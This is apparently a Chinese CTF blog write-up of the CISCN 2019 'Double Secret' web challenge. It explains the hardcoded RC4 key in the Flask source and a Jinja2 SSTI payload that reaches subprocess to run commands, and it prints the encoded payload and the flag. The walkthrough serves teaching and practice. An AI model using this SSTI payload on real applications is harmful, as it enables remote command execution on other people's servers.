---
title: "[CISCN 2019 华东南] Double Secret：RC4 密钥写死 + SSTI 模板注入拿 flag（9 图）"
date: 2026-12-19 10:12:00 +0800
categories: [CTF竞赛]
tags: [CTF, SSTI, RC4, Jinja2, 模板注入, subclasses, 命令执行, WP]
---

{% raw %}
CISCN 2019 华东南赛区的一道 Web 题，把 RC4 对称加密和 Jinja2 SSTI 串在一起，9 张实操截图跟拍。目录扫描出 /console、/robots.txt、/secret 三个入口，/secret 页面是个类似 PIN 码的验证框。真正的注入点在 /secret?secret=：源码里 secret 参数先用写死的密钥 HereIsTreasure 经 RC4 解密，解密结果直接丢进 render_template_string 当模板渲染，这就是 SSTI。过滤函数 safe() 看着像拦截，命中关键字时只是返回一句提示、原串照样参与渲染，等于没拦；另一处 if 'ciscn' in a.lower() 挡的是渲染结果里出现 ciscn，而本题 flag 是 NSSCTF 开头，不受影响。payload 用 Jinja2 的 {{''.__class__.__mro__[-1].__subclasses__()[239]('tac /f*',shell=True,stdout=-1).communicate()[0].strip()}} 从 object 的子类列表里取 subprocess 类执行命令，再用 HereIsTreasure 把整段 payload 做 RC4 加密、文本编码、URL 编码后传给 secret，拿到 NSSCTF{76d73ab2-0237-4862-b693-ba7456e57fd5}。文章附源码逐行解读表和完整编码后的 payload。

## [CISCN 2019华东南]Double Secret
![image-20261219101238-ki0lmh0](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219101238-ki0lmh0.png)
目录扫描
```
[21:13:21] 200 -    2KB - /console
[21:14:14] 200 -   17B  - /robots.txt
[21:14:15] 200 -   57B  - /secret
```
![image-20261219101454-2yop8ej](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219101454-2yop8ej.png)
类似pin码的东西
![image-20261219101521-5hp7tnm](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219101521-5hp7tnm.png)
![image-20261219101541-wlvjf0g](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219101541-wlvjf0g.png)
![image-20261219101633-kv6vwf3](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219101633-kv6vwf3.png)
![image-20261219101939-zhpd0ua](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219101939-zhpd0ua.png)
找到注入点
![image-20261219102027-cwdja75](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219102027-cwdja75.png)
```
secret = request.args.get('secret')
if(secret==None):
    return 'Tell me your secret.I will encrypt it so others can\'t see'
rc = rc4_Modified.RC4("HereIsTreasure")
deS = rc.do_crypt(secret)
a = render_template_string(safe(deS))
if 'ciscn' in a.lower():
    return 'flag detected!'
return a
```
```
代码	意思
secret=request.args.get('secret')	//读 GET 参数 secret
RC4("HereIsTreasure")	//用写死的密钥创建 RC4，密钥直接写在源码里
do_crypt(secret)	//RC4 是对称的，加密和解密同一操作；服务端把你传入的当密文解密
render_template_string(safe(deS))	//解密后的内容直接作为 Jinja2 模板渲染，这是 SSTI
safe(deS)	//过滤函数：命中关键字时返回 'class' is not allowed. Secret is  + 原串，原串没删，照样渲染，相当于没拦
if 'ciscn' in a.lower()	//渲染结果含 ciscn 就拒绝（本题 flag 是 NSSCTF{...}，不影响）
```
密码告诉我们了然后就是RC4的解密
```
{{''.__class__.__mro__[-1].__subclasses__()[239]('tac /f*',shell=True,stdout=-1).communicate()[0].strip()}}
```
RC4+Encode text（编码文本）+URL Encode
![image-20261219104920-hw02zjz](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219104920-hw02zjz.png)
```
%2E%14%1E%12%C3%A484mg%C2%9C%C3%8B%00%C2%81%C2%8D%C2%B8%C2%97%0B%C2%9EF;%C2%88m%C3%9B?[%C2%ACv%C2%B6m%C3%9F'%C3%A5%2E%C2%87L%C3%85%1B%C3%B4;%C3%9BD%C2%92%C3%84%C3%99?]%C3%A4'%C3%AD%C3%BARma%C2%ABej%C3%9Dx%04%C3%97%C2%B1O%1D%C3%B9%C3%89%2D%C2%A8%5C?%08$%C3%BDK%C3%94,%C3%B4!%C3%9E9%10p5J%C2%82%C3%9BN%C2%B6%C2%BF%C2%A5%C3%86%C3%BA%C2%84%C2%AEis%C3%88%C2%BA%C3%BC%C2%A4%C3%BBhO%C3%B7%C3%8C%1C%C2%99?
```
![image-20261219104935-8cvno75](https://toxic1-sudo.github.io/assets/posts/ciscn2019-double-secret-rc4-ssti/image-20261219104935-8cvno75.png)
得到flag
```
NSSCTF{76d73ab2-0237-4862-b693-ba7456e57fd5}
```
{% endraw %}
